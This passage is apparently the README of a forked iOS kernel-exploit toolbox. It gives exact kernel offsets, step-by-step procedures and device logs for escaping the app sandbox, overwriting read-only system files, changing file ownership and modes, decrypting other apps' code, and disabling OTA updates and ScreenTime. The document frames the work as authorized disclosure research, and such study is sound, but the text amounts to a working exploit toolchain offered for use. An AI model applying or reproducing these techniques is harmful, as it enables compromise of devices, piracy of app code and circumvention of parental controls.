(sbx) escaped!
[primtest] sbx_escape=0
[primtest] post-sbx kread pid=655 postFileWrite=1
panics 26 before == 26 after
```

The escape is process-local and ephemeral (no persistence; re-run after relaunch; reboot
clears it).

### VFS overwrite — `vm_map_entry` prot patch

`vfs_overwritefile(to, from)` writes a read-only file without changing its mode:

1. `open(to, O_RDONLY)` + size; `open(from, O_RDONLY)`; reject if `from_size > to_size`.
2. `mmap(to_data, 0x100000000, to_size, PROT_READ, MAP_SHARED, to_fd, 0)`.
3. `task = ds_get_our_task()`; `vm_map = kread64(task+0x28)`; find the `vm_map_entry`
   covering `to_data` (walk `vm_map+0x00`, fallback `+0x08`; entry `next +0x08`,
   `start +0x10`, `end +0x18`).
4. Patch the entry's flags u32 at **`entry+0x38`**:

| bits | field | mask | shift |
|---|---|---|---|
| 4..6 | `prot` | `0x70` | 4 |
| 8..11 | `maxprot` | `0xf00` | 8 |

Set both to `3` (read+write) with a read-modify-write, `memcpy` the source over the mapping,
zero any trailing bytes, then `munmap`. The `MAP_SHARED` write goes through the page cache
to the file; its mode/owner are unchanged. `vfs_overwritebytes` does the same with a
`MAP_PRIVATE` mapping at an offset; `vfs_zerofile`/`vfs_zeropage` zero ranges.

Device receipt (a `0444` file `AAAAAAAAAAAAAAAA`, source `BBBBBBBBBBBBBBBB`):

```
(vfs) patching entry flags: 0x1004110 -> 0x1004330
vfs_overwritefile=0 content=BBBBBBBBBBBBBBBB
```

`0x1004110 → 0x1004330` is exactly `prot 1→3`, `maxprot 1→3`. All VFS-backed UI features
(Custom/Font/Card/MobileGestalt/SpringBoard files, OTA/ScreenTime plists) use this path.

### File Manager and the 27.0 namecache

The File Manager lists directories by walking the vnode namecache (derived from
`cache_enter` `0xfffffff00ad9e29c`, confirmed on device):

| Structure | Offset | Field |
|---|---|---|
| `vnode` | `+0x30` | `v_ncchildren.tqh_first` |
| `vnode` | `+0x38` | `v_ncchildren.tqh_last` |
| `namecache` | **`+0x50`** | **`nc_vp`** (child vnode; **0 = negative entry**) |
| `namecache` | **`+0x48`** | **`nc_dvp`** (directory vnode) |
| `namecache` | `+0x58` | hash (u32) |
| `namecache` | **`+0x60`** | **`nc_name`** (string pointer) |
| `namecache` | `+0x10` / `+0x18` | `nc_child.tqe_next` / `.tqe_prev` |

Device dump: `rootvnode+0x30 → nc`; `nc+0x48 = rootvnode`, `nc+0x50 = 0` (negative),
`nc+0x58 = 0x8524f9d3` (hash), `nc+0x60` → `".tmp.cDbzfqeS1y"`. Upstream lara used
`ONC_VP=0x48` (reads `nc_dvp`, rejects `vp == self`) and `ONC_NAME=0x58` (reads the hash).
The fork sets `ONC_VP=0x50`, `ONC_NAME=0x60`, `ONC_DVP=0x48`, `ONC_NEXT=0x10`,
`ONC_PREV=0x18`:

* `verifyncache()` walks `rootvnode+0x30` (≤ 64 entries), requires `nc_vp != 0` heap ptr
  and readable `nc_name`; logs `ncache ok: child='dev' vp=… type=2 dvp_match=1`.
* `vfs_listdir(path, …)` requires a directory vnode (`vtype == 2`), walks `dvn+0x30` via
  `+0x10`, reads name at `+0x60` and vp at `+0x50`, **skips negative entries (`vp == 0`)**
  and `.`/`..`, resolves one-hop symlinks, returns `name` + `d_type`.
* `vnode.m` `vn_childvnode()` also **continues** past negative entries instead of breaking.

Device receipt: `vfs_listdir("/") count=10` — `dev private sbin usr System var Library
Applications etc tmp`.

### APFS chown/mode

`apfs.m` walks `vnode → fsnode` and edits `uid` at `fsnode+0x80`, `gid` at `+0x84`, `mode`
at `+0x88`, then verifies with `stat`. Device receipt:

```
apfs_own(1234,1234) r=0 uid=1234 gid=1234
apfs_own(501,501)  r=0
apfs_mod(0100444)  r=0 mode=444
```

Backs the 3-app bypass (APFS ownership/xattr edits) and ScreenTime prefs restore.

### App Decrypt — rewriting a `vm_map_copy` entry

App Decrypt reads an encrypted Mach-O's `__TEXT` from the target process by temporarily
rewriting a shared-memory `vm_map_copy` entry to point at the target's `vm_object`. The
27.0 layouts (device-validated in the self-test):

* **`vm_map`**: first entry at **`+0x00`** (static analysis; see note below), links at
  `+0x08..+0x18`, `nentries` at **`+0x28`**, page_shift `+0x2c`, lock `+0x30`, pmap `+0x58`.
* **`vm_map_entry` (0x40 B)**: `next +0x08`, `start +0x10`, `end +0x18`, `object_or_delta
  +0x28` (low 2 bits tag; 0 = object, 3 = submap/delta), `alias:12 | offset:52 +0x30`,
  flags `+0x38` (prot `0x70>>4`, maxprot `0xf00>>8`), wired counts `+0x3c/+0x3e`.
* **`vm_named_entry`**: `+0x10` = backing `vm_map_copy*`, `+0x18` offset, `+0x20` size,
  `+0x28` offset in backing, `+0x30` flags.
* **`vm_map_copy`**: first entry at **`+0x00`** (old lara used `+0x20`, which is the size),
  `+0x08` last, `+0x10` offset, `+0x20` size, `+0x28` nentries, `+0x2c` page_shift/flags.
* **`vm_object`**: size `+0x18`, refcount `+0x28`.

`vmmapremotepage(vm_map, addr)` finds the entry, computes `obj = raw & ~3` and `objoffs =
alias & ~0xfff`, allocates a local page, makes a memory object via
`mach_make_memory_entry_64`, reads `namedentry+0x10` → `vm_map_copy`, then the first entry
at `vm_map_copy+0x00`, increments `vm_object` refcount at `+0x28`, rewrites the entry's
`object` and `alias/offset`, writes the 0x40-byte entry back with `kwrite_buf`, and
`mach_vm_map`s one page from the memory object. Device self-test (magic
`0x1122334455667788`):

```
[dectest] mapped=0x... got=0x1122334455667788 expect=0x1122334455667788 PASS
```

**Port note:** `vfs.m` walks both `vm_map+0x00` and `+0x08` (robust to the header layout).
The `TaskRop/vm.m` decrypt path uses `off_vm_map_header_links_next` / `nentries`; in this
fork's `>= 27.0` block those are still `0x8` / `0x20`, while the static 24A435 analysis
found `+0x00` / `+0x28`. The device decrypt self-test passed in `run_62_primtest.log` with
this build; the related `laraTERMINUS` port applies the `0x0`/`0x28` correction. If you see
decrypt walk failures, check those two offsets first (see [docs/POST_EXPLOIT_SBX_VFS.md](docs/POST_EXPLOIT_SBX_VFS.md#app-decrypt)).

### OTA and ScreenTime without RemoteCall

`/private/var/db/com.apple.xpc.launchd/disabled.plist` is edited and written through VFS
instead of a launchd `RemoteCall`:

1. read original bytes; parse mutable dictionary;
2. set `label = @YES` (disable) or remove the key (enable);
3. serialize XML plist; retry binary plist if larger; reject if still larger than original;
4. pad with `\n` to the exact original length; write temp file;
5. `vfs_overwritefile(disabled.plist, tmp)`; re-read and verify it parses as a dictionary.

| Feature | Labels |
|---|---|
| **OTA disable** | `com.apple.mobile.softwareupdated`, `com.apple.OTATaskingAgent`, `com.apple.softwareupdateservicesd`, `com.apple.mobile.NRDUpdated` |
| **ScreenTime disable** | `com.apple.ScreenTimeAgent`, `com.apple.UsageTrackingAgent`, `com.apple.homed`, `com.apple.familycircled` |

`ota_set_disabled` / `screentime_disable` call the VFS writer directly (no launchd
`RemoteCall`); logs `[OTA] disabled.plist via vfs overwrite r=0 bytes=… verify=1`. A reboot
is required for launchd to apply the plist. ScreenTime also backs up/removes prefs, kills
the agent processes, and restores prefs with `apfs_own`/`apfs_mod` on enable.

**Receipt caveat:** in `run_62_primtest.log`, the OTA/ScreenTime smoke calls returned
`false` because the app sandbox's read of `disabled.plist` hit `EPERM` (`read target failed
errno=1`) in that run; the project notes record the user confirming OTA/ScreenTime working
on device once the SBX read-write `"/"` escape / VFS path is active. Verify the read/write
roundtrip on your device after running the SBX escape.

### Post-exploit feature matrix

| Feature / path | Status | Mechanism / evidence |
|---|---|---|
| libkrw init / slide pin / selftest / ANE cap fix | **ENABLED + TESTED** | run7, run12; captest 150/150 loads; cap `0x80 → 0x7fffffff` |
| VFS init / overwrite / zero | **ENABLED + TESTED** | flags `0x1004110 → 0x1004330`; content `AAAA… → BBBB…` |
| File Manager `vfs_listdir` (namecache) | **ENABLED + TESTED** | `ncache ok child='dev' type=2 dvp_match=1`; root list count=10 |
| APFS ownership / mode | **ENABLED + TESTED** | uid/gid 1234 + restore 501/501; mode 0444 |
| App Decrypt | **ENABLED + TESTED** | self-test PASS in run_62 (magic roundtrip); user-confirmed |
| SBX escape Option B | **ENABLED + TESTED** | `sbx_escape=0`, open `/var/mobile/.rooootwashere` fd=11, `escaped!`, panics 26==26 |
| 3-app bypass / hidden icons / VarClean / Font / Card / Custom / MobileGestalt / SpringBoard file features | **ENABLED, user-confirmed** | via VFS/APFS/SBX paths |
| OTA / ScreenTime (VFS/plist, no RemoteCall) | **ENABLED, user-confirmed** | plist writer via `vfs_overwritefile`; run_62 smoke logged read EPERM (`errno=1`) before SBX; re-test after SBX |
| kcall, JIT, launchd RemoteCall UI tweaks | **GUARDED** | SpringBoard RemoteCall itself works via synthetic worker thread — see [docs/REMOTECALL.md](docs/REMOTECALL.md) and [docs/LIFECYCLE_FIX.md](docs/LIFECYCLE_FIX.md) |
| RO/SPTM `ucred`/`proc_ro`/`thread_ro` writes, `sbx_elevate` | **GUARDED** | see below |
| Panic/ASLR/crashproc, launchd stash, persistence | **GUARDED / NONE** | see below |

---

## Guarded features & why

| Feature | Guard | Why |
|---|---|---|
| **kcall / launchd stash / RO `thread_ro` writes** | `ds_supports_kcall()` = false; stash-to-launchd disabled; no direct `thread_ro` writes | `thread_ro` is in the RO zone `[0xffffffe090000000, 0xffffffe0de000000)`; the kernel updates it only via RO-safe helpers. **Panic 42**: direct kwrite to `tro+0x30` faulted at static `0x8c1d3d8`, FAR `0xffffffe0dde9a350`, ESR `0x9600004f` ("write permission fault L3"), GZAlloc zone `threads_ro`. SpringBoard RemoteCall uses the kernel-authorized TRO swap and JOP-disable NO_PTRAUTH exception-reply path instead — see [docs/REMOTECALL.md](docs/REMOTECALL.md). |
| **JIT / SpringBoard RemoteCall UI tweaks** | depend on RemoteCall (`ptrace`/ObjC) | Need a live task/thread hijack — the same thread-state/RO/PAC problem. |
| **RO/SPTM writes (`ucred`, `proc_ro`, `thread_ro`)** | never attempted; `krw_va_to_pa` disabled; `sbx_elevate()` returns -1 | Those zones are read-only; an ANE store faults and panics. `sbx_elevate` also assumed `proc+0x10` was `ucred`; on 27.0 `proc+0x10` is the parent pointer (`ucred` is `proc+0x18 → proc_ro → +0x30`). |
| **Panic button** | `laramgr.panic()` logs "disabled in data-only libkrw port (RO write not supported)" | Would write `kernel_base` (kernel text/RO) → guaranteed fault. |
| **ASLR toggle / crashproc** | `toggleaslr()` = -1, `crashproc()` = -1 | launchd `p_flag` / thread saved-state writes are RO or thread-state. |
| **Persistence (`transfer_krw_to_launchd`)** | returns false with a log | Requires RemoteCall/kcall to launchd. |
| **Watchdog** | keep walks bounded; run heavy features from the UI after init | Long main-thread ANE walks can trip the watchdog (observed signal 9 in one smoke run). |
| **Leak-pin variance** | 10 init attempts, `krw_fini()` cleanup + 1.5 s backoff | ~44% per attempt in early runs; reboot if ANE state stays dirty. |

---

## Validation summary

All on the 24A435 device (`iPhone17,5`); panics are counted from `systemCrashLogs`.

| Run | Slide | Result |
|---|---|---|
| `run7_console.log` | `0x45a20000` | libkrw pin 86 loops/12 hits, `C=0x39400`, selftest PASS, `proc+0x60` pid=804, `proc+0x28` write/restore PASS, panics 22==22 |
| `run12_console.log` | `0x45a20000` | pin 425 loops/22 hits, kread/write 8/16/32/64 PASS, restore PASS, panics 22==22 |
| `run_captest.log` | — | ANE cap raised `D+0x7c=0x7fffffff`; `[captest] ok=150/150 loads=217`; no panic |
| `run_62_primtest.log` | `0x3f328000` | APFS, VFS overwrite, root listdir count=10, decrypt self-test PASS, SBX Option B `sbx_escape=0` + `escaped!`, post-SBX kread/write PASS, panics 26==26; OTA/ScreenTime smoke returned false on `disabled.plist` read EPERM (re-test after SBX; user-confirmed working) |
| `run_62d_primtest.log` | — | slide pin failed after 512 loops (`-7`), `ds_run` retry loop exhausted 8 attempts in that build; no new panic — motivates reboot/relaunch recovery and 10-attempt retry |
| `run_primtest1.log` | `0x38048000` | namecache device dump: `rootvnode+0x30`, `nc_dvp=+0x48`, `nc_vp=+0x50` (0 = negative), `nc_name=+0x60` |

Panic history that shaped the guards: panics 25/26 (SBX duplicate-bucket list corruption),
panic 42 (`thread_ro` RO-zone write), panics from `V64=0` kread calibration (FAR `0x70`),
early libkrw panics 17–20 (PAC top-byte misclassification, model-key collisions, benign
model left loaded), run10 panic 21 (`krw_va_to_pa`), and panic 27 (pre-existing sandbox
`sfree on freed allocation` at exit). Details and exact instruction addresses are in
[docs/EXPLOITATION.md](docs/EXPLOITATION.md) and
[docs/POST_EXPLOIT_SBX_VFS.md](docs/POST_EXPLOIT_SBX_VFS.md).

---

## Repository layout

```
lara/
  kexploit/
    libkrw.h/.m                 F2 backend: slide pin, kread/kwrite, ANE ctx walk, cap fix
    f2leak_tpl.hwx              21-op read model template (294,912 B)
    leak23.hwx                  23-op write model template (294,912 B)
    krw_bridge.h/.m              lara ds_* wrappers over libkrw
    offsets.h/.m                27.0 24A435 offsets (vm_map, namecache, proc_ro, thread/task)
    pe/sbx.m                    SBX escape Option B (single-node relink)
    pe/vfs.m                    VFS init, overwrite, namecache listdir
    pe/vnode.m                  vnode helpers (skip negative namecache entries)
    pe/apfs.m                   APFS chown/mode
    decrypt.h/.m, TaskRop/vm.*  App Decrypt + vm_map_copy rewrite
    ota.m, screentime.m         disabled.plist via VFS (no RemoteCall)
    TaskRop/RemoteCall.*        ported RemoteCall (thread_ro writes guarded/removed)
    rctest.h/.m                 read-only RC probe/dump helpers
  classes/laramgr.swift         UI manager: exploit run, VFS/SBX/OTA/ScreenTime/guards
  lara.swift                    app entry + CLI test modes (-primtest, -captest, -autorun, ...)
  views/, PartyUI/, funcs/, ... lara UI and helpers (upstream)
docs/                           EXPLOITATION.md, POST_EXPLOIT_SBX_VFS.md, LIBKRW_API.md, BUILD.md
scripts/, ipabuild.sh, lara.xcodeproj     build files (upstream)
```

Excluded from this fork: prebuilt `*.ipa` / `*.ipa.zip`, `build/`, `__pycache__/`,
`.DS_Store`, Xcode user data.

---

## Credits

* **Upstream lara** — [rooootdev/lara](https://github.com/rooootdev/lara) and its
  contributors: the toolbox UI, feature set, and original upstream exploit path.
  Upstream credits include opa334 (kernel exploit PoC, ChOma, XPF), AppInstaller iOS
  (offsets), AlfieCG (`libgrabkernel2`), 0xjohnny (OTA blocker), and everyone who
  contributed.
* **Terminus / Revealer-team** — the public `krw_*` API and profile tooling used by the
  related `laraTERMINUS` port (not included in this repo).
* **libkrw** — the libkrw-style kernel R/W harness and API conventions.
* **CVE-2026-132412** — the public decmpfs uninitialized-page leak writeup
  (<https://willenborg.dev/blog/missed-a-spot/>), used here as the KASLR slide oracle.
* **ClearSword** — [TheRealClarity/ClearSword](https://github.com/TheRealClarity/ClearSword)
  and the accompanying writeup, used as the style reference for documenting exploitation.
* **Our work** — the ANE F2 plane-ID exploitation chain, F2-B stack-write/kread/kwrite
  primitives, CVE-2026-132412 slide pin, libkrw F2 backend, and the data-only post-exploit
  SBX/VFS implementation (SBX escape Option B, VFS overwrite, namecache File Manager, APFS,
  App Decrypt, OTA/ScreenTime via VFS).
* **Profiles & signing** — `Ping-2o/ios-offsets-db` (generated Terminus/lara profiles,
  Ed25519 signing) and the read-only `lara-f2.pages.dev` profile Worker/Pages endpoint.

---

## Disclaimer & authorized research

This is **AI-generated security research** for coordinated disclosure. It targets only the
project owner's own iPhone 16e (`iPhone17,5`, iOS 27.0 RC `24A435`) and Apple's publicly
shipped firmware. The code is a data-only kernel read/write port; it does not implement
RO/SPTM writes, kcall, or persistence, and the guarded paths return errors or log only.

Do not run this on any device you do not own or lack explicit authorization to test. The
software is provided **as is**, without warranty of any kind; kernel R/W tooling can panic,
reboot, or corrupt a device. Re-verify every offset and address against your own exact
binary before use — none of these values should be assumed portable to another build.

If you are an Apple security engineer or a researcher coordinating disclosure, the
artifacts in this repository (instruction offsets, model templates, and device receipts
summarized in the docs) are intended to make every claim checkable.
